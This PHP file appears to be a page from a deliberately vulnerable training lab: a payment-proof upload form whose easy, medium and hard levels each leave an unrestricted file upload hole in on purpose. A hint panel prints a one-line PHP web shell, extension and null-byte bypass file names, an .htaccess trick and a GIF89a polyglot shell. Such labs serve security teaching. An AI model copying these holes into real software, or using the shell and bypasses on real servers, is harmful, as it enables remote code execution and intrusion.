<?php
/**
 * PAYMENT UPLOAD PAGE
 * VULNERABILITY: Unrestricted File Upload - Can upload PHP shells
 */
require_once __DIR__ . '/../config.php';

$difficulty = getDifficulty();
$error = '';
$success = '';
$uploadedFile = '';

if (!isLoggedIn()) {
    redirect('/auth/login.php', 'Please login to upload payment proof.', 'warning');
}

if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_FILES['payment_proof'])) {
    $file = $_FILES['payment_proof'];
    $originalName = $file['name'];
    $tmpName = $file['tmp_name'];
    $fileSize = $file['size'];
    $fileError = $file['error'];
    
    // Log the upload attempt
    logPayload('upload', '/upload/payment.php', "filename=$originalName, size=$fileSize, type=" . $file['type']);
    
    if ($fileError !== UPLOAD_ERR_OK) {
        $error = 'Upload error occurred.';
    } else {
        $uploadDir = __DIR__ . '/../uploads/';
        
        if ($difficulty === 'easy') {
            // VULNERABLE: No validation at all!
            $targetPath = $uploadDir . $originalName;
            
            if (move_uploaded_file($tmpName, $targetPath)) {
                $success = 'File uploaded successfully!';
                $uploadedFile = '/uploads/' . $originalName;
                
                // Save to database
                $stmt = $conn->prepare("INSERT INTO uploads (user_id, filename, original_name, file_path) VALUES (?, ?, ?, ?)");
                $userId = getCurrentUserId();
                $stmt->bind_param("isss", $userId, $originalName, $originalName, $uploadedFile);
                $stmt->execute();
                $stmt->close();
            } else {
                $error = 'Failed to move uploaded file.';
            }
            
        } elseif ($difficulty === 'medium') {
            // VULNERABLE: Client-side validation only + weak blacklist
            $blacklist = ['php', 'phtml', 'php3', 'php4', 'php5'];
            $ext = strtolower(pathinfo($originalName, PATHINFO_EXTENSION));
            
            // Weak check - can be bypassed with .php.jpg or .pHp
            if (in_array($ext, $blacklist)) {
                $error = 'PHP files are not allowed!';
            } else {
                $newName = uniqid() . '_' . $originalName;
                $targetPath = $uploadDir . $newName;
                
                if (move_uploaded_file($tmpName, $targetPath)) {
                    $success = 'File uploaded successfully!';
                    $uploadedFile = '/uploads/' . $newName;
                    
                    $stmt = $conn->prepare("INSERT INTO uploads (user_id, filename, original_name, file_path) VALUES (?, ?, ?, ?)");
                    $userId = getCurrentUserId();
                    $stmt->bind_param("isss", $userId, $newName, $originalName, $uploadedFile);
                    $stmt->execute();
                    $stmt->close();
                } else {
                    $error = 'Failed to move uploaded file.';
                }
            }
            
        } else { // hard
            // VULNERABLE: MIME check but can be bypassed with polyglot files
            $allowedMimes = ['image/jpeg', 'image/png', 'image/gif', 'application/pdf'];
            $finfo = finfo_open(FILEINFO_MIME_TYPE);
            $mimeType = finfo_file($finfo, $tmpName);
            finfo_close($finfo);
            
            if (!in_array($mimeType, $allowedMimes)) {
                $error = "Invalid file type: $mimeType. Only images and PDFs allowed.";
            } else {
                // Still uses original extension - polyglot bypass possible
                $newName = uniqid() . '_' . $originalName;
                $targetPath = $uploadDir . $newName;
                
                if (move_uploaded_file($tmpName, $targetPath)) {
                    $success = 'File uploaded successfully!';
                    $uploadedFile = '/uploads/' . $newName;
                    
                    $stmt = $conn->prepare("INSERT INTO uploads (user_id, filename, original_name, file_path) VALUES (?, ?, ?, ?)");
                    $userId = getCurrentUserId();
                    $stmt->bind_param("isss", $userId, $newName, $originalName, $uploadedFile);
                    $stmt->execute();
                    $stmt->close();
                } else {
                    $error = 'Failed to move uploaded file.';
                }
            }
        }
    }
}

// Get user's previous uploads
$stmt = $conn->prepare("SELECT * FROM uploads WHERE user_id = ? ORDER BY created_at DESC LIMIT 10");
$userId = getCurrentUserId();
$stmt->bind_param("i", $userId);
$stmt->execute();
$uploads = $stmt->get_result();
$stmt->close();

$pageTitle = 'Upload Payment Proof';
require_once __DIR__ . '/../includes/header.php';
?>

<div class="page-header">
    <h1 class="page-title">📤 Upload Payment Proof</h1>
    <p class="page-subtitle">Upload your payment receipt or proof of transfer</p>
</div>

<div class="grid grid-2">
    <div class="card">
        <?php if ($error): ?>
            <div class="alert alert-danger"><?= $error ?></div>
        <?php endif; ?>
        
        <?php if ($success): ?>
            <div class="alert alert-success">
                <?= $success ?>
                <?php if ($uploadedFile): ?>
                    <br><a href="<?= $uploadedFile ?>" target="_blank">View uploaded file →</a>
                <?php endif; ?>
            </div>
        <?php endif; ?>
        
        <form method="POST" enctype="multipart/form-data">
            <div class="form-group">
                <label class="form-label">Select File</label>
                <input type="file" name="payment_proof" class="form-control" required>
                <small style="color: var(--text-muted);">
                    <?php if ($difficulty === 'easy'): ?>
                        Any file type accepted
                    <?php elseif ($difficulty === 'medium'): ?>
                        Images and documents only (PHP blocked)
                    <?php else: ?>
                        Images and PDFs only (MIME validated)
                    <?php endif; ?>
                </small>
            </div>
            
            <button type="submit" class="btn btn-primary">Upload File</button>
        </form>
        
        <hr style="margin: var(--space-xl) 0; border-color: var(--border-color);">
        
        <h3>Your Recent Uploads</h3>
        <?php if ($uploads->num_rows > 0): ?>
            <table class="table">
                <tr>
                    <th>Filename</th>
                    <th>Date</th>
                    <th>Action</th>
                </tr>
                <?php while ($upload = $uploads->fetch_assoc()): ?>
                <tr>
                    <td><?= htmlspecialchars($upload['original_name']) ?></td>
                    <td><?= $upload['created_at'] ?></td>
                    <td><a href="<?= $upload['file_path'] ?>" target="_blank">View</a></td>
                </tr>
                <?php endwhile; ?>
            </table>
        <?php else: ?>
            <p style="color: var(--text-muted);">No uploads yet.</p>
        <?php endif; ?>
    </div>
    
    <div class="card">
        <div class="card-header">
            <h2 class="card-title">🎯 File Upload Attack Lab</h2>
        </div>
        
        <div class="hint-box" style="margin: 0;">
            <div class="hint-title">Vulnerability: Unrestricted File Upload</div>
            <div class="hint-content">
                <p><strong>Difficulty:</strong> <?= strtoupper($difficulty) ?></p>
                <p><strong>Goal:</strong> Upload a PHP web shell to get RCE!</p>
                <hr style="margin: 10px 0; border-color: var(--border-color);">
                
                <?php if ($difficulty === 'easy'): ?>
                    <p>✅ No file validation at all!</p>
                    <p><strong>Try:</strong> Create <code>shell.php</code>:</p>
                    <pre style="background: var(--bg-primary); padding: 10px; border-radius: 5px; font-size: 0.8rem;">&lt;?php system($_GET['cmd']); ?&gt;</pre>
                    <p>Then visit: <code>/uploads/shell.php?cmd=whoami</code></p>
                    
                <?php elseif ($difficulty === 'medium'): ?>
                    <p>⚠️ Extension blacklist in place</p>
                    <p><strong>Bypasses to try:</strong></p>
                    <ul>
                        <li><code>shell.php.jpg</code> (double extension)</li>
                        <li><code>shell.pHp</code> (case variation)</li>
                        <li><code>shell.php%00.jpg</code> (null byte - older PHP)</li>
                        <li><code>.htaccess</code> upload to enable PHP in jpg files</li>
                    </ul>
                    
                <?php else: ?>
                    <p>⚠️ MIME type validation</p>
                    <p><strong>Bypasses to try:</strong></p>
                    <ul>
                        <li>Polyglot file (valid image + PHP)</li>
                        <li>PHP in EXIF metadata</li>
                        <li>GIF89a header + PHP code</li>
                    </ul>
                    <p><strong>Polyglot example:</strong></p>
                    <pre style="background: var(--bg-primary); padding: 10px; border-radius: 5px; font-size: 0.8rem;">GIF89a
&lt;?php system($_GET['cmd']); ?&gt;</pre>
                <?php endif; ?>
            </div>
        </div>
    </div>
</div>

<?php require_once __DIR__ . '/../includes/footer.php'; ?>
